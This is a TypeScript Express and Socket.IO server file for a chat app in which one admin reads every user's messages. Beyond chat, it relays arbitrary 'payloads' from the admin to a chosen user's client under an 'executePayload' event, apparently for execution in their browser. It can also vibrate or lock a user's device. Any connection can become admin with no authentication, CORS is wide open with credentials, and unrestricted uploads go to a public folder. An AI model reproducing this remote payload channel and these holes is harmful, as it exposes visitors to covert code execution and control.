import type { Express } from "express";
import { createServer, type Server } from "http";
import { Server as SocketIOServer } from "socket.io";
import { storage } from "./storage";
import { randomUUID } from "crypto";
import multer from "multer";
import path from "path";
import fs from "fs";

// Configure multer for file uploads
const upload = multer({
  storage: multer.diskStorage({
    destination: (req: any, file: any, cb: any) => {
      const uploadDir = path.join(process.cwd(), 'public', 'uploads');
      if (!fs.existsSync(uploadDir)) {
        fs.mkdirSync(uploadDir, { recursive: true });
      }
      cb(null, uploadDir);
    },
    filename: (req: any, file: any, cb: any) => {
      const uniqueName = `${Date.now()}-${randomUUID()}${path.extname(file.originalname)}`;
      cb(null, uniqueName);
    }
  }),
  limits: {
    fileSize: 10 * 1024 * 1024, // 10MB limit
  }
});

export async function registerRoutes(app: Express): Promise<Server> {
  const httpServer = createServer(app);
  
  // Socket.IO server setup
  const io = new SocketIOServer(httpServer, {
    cors: {
      origin: "*",
      methods: ["GET", "POST"],
      allowedHeaders: ["*"],
      credentials: true
    },
    path: "/socket.io"
  });

  // Store admin socket reference
  let adminSocket: any = null;
  
  // Connected users map: socketId -> user data
  const connectedUsers = new Map();
  
  // File upload endpoint
  app.post('/api/upload', upload.single('file'), (req: any, res: any) => {
    if (!req.file) {
      return res.status(400).json({ error: 'No file uploaded' });
    }
    
    const fileUrl = `/uploads/${req.file.filename}`;
    res.json({ url: fileUrl, type: req.file.mimetype });
  });

  // Socket.IO event handlers
  io.on('connection', (socket) => {
    console.log('User connected:', socket.id);

    // User joins the chat
    socket.on('join', async (data) => {
      const { username, userId } = data;
      
      let user;
      if (userId) {
        user = await storage.getUser(userId);
        if (user) {
          console.log(`Existing user found: ${user.username}, incoming username: ${username}`);
          // Check if username has changed and update it
          if (username && username !== user.username) {
            await storage.updateUser(userId, { 
              username: username,
              socketId: socket.id, 
              isOnline: true 
            });
            user.username = username; // Update local copy
            console.log(`Username updated: ${user.username} (${user.id})`);
          } else {
            await storage.updateUser(userId, { socketId: socket.id, isOnline: true });
            console.log(`User reconnected with same username: ${user.username}`);
          }
        }
      }
      
      if (!user) {
        // Create new user
        const finalUsername = username || `Guest_${Math.floor(Math.random() * 9999)}`;
        user = await storage.createUser({
          username: finalUsername,
          socketId: socket.id,
          isOnline: true
        });
        
        // Send userId back to client
        socket.emit('assignUserId', { userId: user.id });
      }
      
      connectedUsers.set(socket.id, user);
      
      // Update admin with new user list
      const users = await storage.getAllUsers();
      io.emit('connectedUsers', users.filter(u => u.isOnline));
      
      console.log(`User joined: ${user.username} (${user.id})`);
    });

    // Handle user logout (when switching accounts)
    socket.on('userLogout', async (data) => {
      const { userId } = data;
      if (userId) {
        await storage.updateUser(userId, { isOnline: false, socketId: null });
        console.log(`User logged out: ${userId}`);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
      }
    });

    // Update user info (when username changes)
    socket.on('updateUser', async (data) => {
      const { username, userId } = data;
      const user = connectedUsers.get(socket.id);
      
      if (user && username && username !== user.username) {
        // Update user in database
        await storage.updateUser(user.id, { username });
        
        // Update local user data
        user.username = username;
        connectedUsers.set(socket.id, user);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
        
        console.log(`User updated: ${user.username} (${user.id})`);
      }
    });

    // Admin joins
    socket.on('joinAdmin', async () => {
      adminSocket = socket;
      const users = await storage.getAllUsers();
      const groups = await storage.getAllGroups();
      
      socket.emit('connectedUsers', users.filter(u => u.isOnline));
      socket.emit('groupChats', groups);
      
      console.log('Admin connected');
    });

    // Request new userId
    socket.on('requestUserId', () => {
      const userId = randomUUID();
      socket.emit('assignUserId', { userId });
    });

    // User sends message
    socket.on('sendMessage', async (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      const message = await storage.createMessage({
        senderId: user.id,
        receiverId: null, // Admin receives all user messages
        content: data.content,
        messageType: data.type || 'text',
        isFromAdmin: false
      });
      
      // Send to admin
      if (adminSocket) {
        adminSocket.emit('newMessage', {
          ...message,
          senderUsername: user.username
        });
      }
    });

    // Admin sends message
    socket.on('adminMessage', async (data) => {
      const { receiverId, content, type = 'text' } = data;
      
      const message = await storage.createMessage({
        senderId: null, // Admin messages have no senderId
        receiverId,
        content,
        messageType: type,
        isFromAdmin: true
      });
      
      // Find user socket and send message
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === receiverId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('newMessage', message);
        }
      }
    });

    // Start chat for user
    socket.on('startChatForUser', async (data) => {
      const { userId } = data;
      
      // Update user settings
      await storage.updateUserSettings(userId, { chatEnabled: true });
      
      // Find user socket and initialize chat
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('initChat');
        }
      }
    });

    // Send payload to user
    socket.on('sendPayload', (data) => {
      const { userId, payload } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('executePayload', { payload });
        }
      }
    });

    // Typing indicators
    socket.on('typing', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userTyping', { userId: user.id, username: user.username });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminTyping');
          }
        }
      }
    });

    socket.on('stopTyping', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userStoppedTyping', { userId: user.id });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminStoppedTyping');
          }
        }
      }
    });

    // Vibrate user device
    socket.on('vibrate', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('vibrate');
        }
      }
    });

    // Lock client
    socket.on('lockClient', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('lockChat');
        }
      }
    });

    // Set auto load
    socket.on('setAutoLoad', async (data) => {
      const { userId, autoLoad } = data;
      await storage.updateUserSettings(userId, { autoLoad });
    });

    // Create group chat
    socket.on('createGroupChat', async (data) => {
      const { name, members } = data;
      
      const group = await storage.createGroup({ name, members });
      
      // Notify all group members
      members.forEach((memberId: string) => {
        const memberSocket = Array.from(connectedUsers.entries())
          .find(([_, user]) => user.id === memberId)?.[0];
        
        if (memberSocket) {
          const memberSocketObj = io.sockets.sockets.get(memberSocket);
          if (memberSocketObj) {
            memberSocketObj.emit('joinGroupChat', { groupId: group.id, groupName: name });
          }
        }
      });
      
      // Update admin
      if (adminSocket) {
        const groups = await storage.getAllGroups();
        adminSocket.emit('groupChats', groups);
      }
    });

    // Get chat history (for admin)
    socket.on('getChatHistory', async (data) => {
      const { userId } = data;
      if (!userId) return;
      
      // Get messages between admin and specific user
      const messages = await storage.getMessagesByUsers(userId);
      socket.emit('chatHistory', messages);
    });

    // Handle disconnect
    socket.on('disconnect', async () => {
      const user = connectedUsers.get(socket.id);
      if (user) {
        await storage.updateUser(user.id, { isOnline: false, socketId: null });
        connectedUsers.delete(socket.id);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
        
        console.log(`User disconnected: ${user.username}`);
      }
    });
  });

  return httpServer;
}
